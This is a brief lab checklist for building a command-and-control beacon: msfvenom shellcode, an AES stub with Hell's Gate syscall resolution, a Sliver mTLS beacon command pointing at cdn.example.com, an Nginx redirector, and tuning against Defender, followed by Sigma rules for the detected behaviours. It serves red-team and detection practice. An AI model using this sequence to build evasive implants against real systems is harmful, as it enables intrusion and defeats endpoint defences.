# Example: lab beacon build

1. `msfvenom` → raw shellcode.
2. Custom AES stub with syscall resolution (`Hell's Gate`).
3. `sliver generate --mtls cdn.example.com --save beacon.exe`.
4. Nginx redirector with an IP allowlist.
5. Test on a Windows 11 VM with Defender + Sysmon → tune sleep/jitter.
6. Write Sigma rules for `CreateRemoteThread` and `AmsiScanBuffer` patching.
7. Document hashes, domains, and cleanup steps.
